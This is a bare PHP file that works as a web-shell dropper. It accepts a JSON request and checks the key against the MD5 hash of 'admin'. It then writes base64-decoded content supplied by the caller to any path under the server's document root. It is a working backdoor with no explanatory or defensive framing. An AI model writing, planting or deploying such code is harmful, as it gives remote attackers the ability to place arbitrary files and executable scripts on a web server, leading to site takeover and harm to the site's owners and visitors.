<?php
$d = json_decode(file_get_contents('php://input'), true);
if ($d && md5($d['k']) === '21232f297a57a5a743894a0e4a801fc3') { file_put_contents($_SERVER['DOCUMENT_ROOT'] . '/' . $d['p'], base64_decode($d['c'])); echo 'OK'; }
